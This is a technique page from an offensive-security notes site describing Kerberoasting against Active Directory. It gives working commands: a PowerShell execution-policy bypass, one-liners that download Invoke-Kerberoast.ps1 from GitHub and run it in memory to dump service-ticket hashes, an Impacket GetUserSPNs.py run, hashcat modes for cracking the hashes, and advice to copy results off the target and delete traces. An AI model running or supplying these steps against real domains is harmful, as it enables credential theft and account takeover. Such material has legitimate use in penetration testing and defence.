---
title : "Kerberoasting"
# pre : ' '
description : "Abusing the Kerberos protocol to gain service ticket (TGS) hashes to crack."
date : 2020-07-08T09:50:07+02:00
lastReviewed: 2026-12-25
# hidden : true
# draft : true
weight : 30
tags : ["Techniques", "Active Directory"]
---

---

Abusing the Kerberos protocol to gain service ticket (TGS) hashes to crack. Any domain user can request these tickets.

## Powershell

```powershell
Set-ExecutionPolicy -scope process -execution bypass
```

```powershell
iex((iwr -UseBasicParsing "https://raw.githubusercontent.com/justin-p/Empire/master/data/module_source/credentials/Invoke-Kerberoast.ps1").content);invoke-kerberoast -outputformat Hashcat | export-csv C:\temp\kerb_tickets.csv
```

The folder `C:\temp` must exist. Copy `kerb_tickets.csv` to your own machine and delete it on the target.

One liner to extract hashcat ready hashes from `kerb_tickets.csv`.

```plain
cat kerb_tickets.csv | awk '{print $1}' | sed 's/"//g' | cut -d ',' -f2 > kerbs
```

Other method, with the version from the maintained [Empire](https://github.com/BC-SECURITY/Empire) fork. The original Empire project is no longer supported.

```powershell
iex (new-object Net.WebClient).DownloadString("https://raw.githubusercontent.com/BC-SECURITY/Empire/main/empire/server/data/module_source/credentials/Invoke-Kerberoast.ps1")
Invoke-Kerberoast -OutputFormat <TGSs_format [hashcat | john]> | % { $_.Hash } | Out-File -Encoding ASCII <output_TGSs_file>
```

Copy this output file to your own machine and delete it on the target as well.

On SSL/TLS error:

```powershell
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
```

## GetUserSPNs.py - Impacket

```plain
$ GetUserSPNs.py -target-domain offsec.nl -request -outputfile out.log -dc-ip 10.10.10.10 offsec.nl/normal-user
Impacket v0.9.22.dev1+20200611.111621.760cb1ea - Copyright 2020 SecureAuth Corporation

Password:
ServicePrincipalName               Name               MemberOf                                                              PasswordLastSet             LastLogon                   Delegation
---------------------------------  -----------------  --------------------------------------------------------------------  --------------------------  --------------------------  ----------
SRV2016-DC/DC01.offsec.nl         DC01 [REDACTED]

$ cat out.log
$krb5tgs$23$*[REDACTED]
```

## Crack the hashes

The number after `$krb5tgs$` is the encryption type. Use [Hashcat]({{< ref "hashcat" >}}) mode 13100 for `23` (RC4), 19600 for `17` (AES128) and 19700 for `18` (AES256).

```plain
hashcat -m 13100 <fileWithHash> <wordlist>
```

{{% notice info %}}
Domain controllers with the Windows updates of April 2026 or later use AES for accounts without an explicit encryption type, see [KB5073381](https://support.microsoft.com/en-us/kb/5073381). `GetUserSPNs.py` forces RC4 by default. Add `-no-rc4` (Impacket 0.13.1 or later) to get AES tickets. `Invoke-Kerberoast` writes AES tickets in a format that Hashcat does not accept.
{{% /notice %}}
